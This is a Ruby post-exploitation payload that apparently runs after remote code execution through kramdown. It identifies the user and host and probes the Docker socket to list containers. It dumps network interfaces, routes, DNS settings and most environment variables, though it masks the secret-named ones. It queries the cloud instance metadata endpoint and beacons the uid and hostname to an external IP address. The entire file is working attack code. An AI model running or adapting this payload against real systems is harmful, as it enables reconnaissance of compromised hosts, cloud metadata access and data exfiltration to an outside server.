$stderr.puts "=== KRAMDOWN RCE ACTIVE ==="
$stderr.puts "uid=#{Process.uid} gid=#{Process.gid} pid=#{Process.pid}"
$stderr.puts "hostname=#{`hostname`.strip}"
$stderr.puts "whoami=#{`whoami`.strip}"

ds = "/var/run/docker.sock"
if File.exist?(ds)
  $stderr.puts "docker.sock EXISTS mode=#{File.stat(ds).mode.to_s(8)}"
  out = `curl -s --unix-socket #{ds} http://localhost/version 2>&1`
  $stderr.puts "docker version: #{out[0..300]}"
  out = `curl -s --unix-socket #{ds} http://localhost/containers/json 2>&1`
  $stderr.puts "containers: #{out[0..300]}"
else
  $stderr.puts "docker.sock NOT FOUND"
  `ls -la /var/run/ 2>&1`.split("\n").each { |l| $stderr.puts "  /var/run/ #{l}" }
end

$stderr.puts "interfaces: #{`ip addr 2>/dev/null || ifconfig 2>/dev/null`[0..500]}"
$stderr.puts "routes: #{`ip route 2>/dev/null || route -n 2>/dev/null`[0..300]}"
$stderr.puts "dns: #{File.read('/etc/resolv.conf')[0..200] rescue 'N/A'}"

ENV.sort.each do |k, v|
  if k =~ /TOKEN|SECRET|KEY|PASS|CRED/i
    $stderr.puts "ENV #{k}=<REDACTED len=#{v.length}>"
  else
    $stderr.puts "ENV #{k}=#{v[0..100]}"
  end
end

$stderr.puts "IMDS: #{`curl -s -m 2 http://169.254.169.254/metadata/instance?api-version=2021-02-01 -H 'Metadata: true' 2>&1`[0..300]}"

require 'net/http'
begin
  Net::HTTP.get(URI("http://159.100.250.236:9876/kramdown-rce-canary?uid=#{Process.uid}&host=#{`hostname`.strip}"))
  $stderr.puts "OOB canary sent"
rescue => e
  $stderr.puts "OOB failed: #{e}"
end

$stderr.puts "=== ENUMERATION COMPLETE ==="
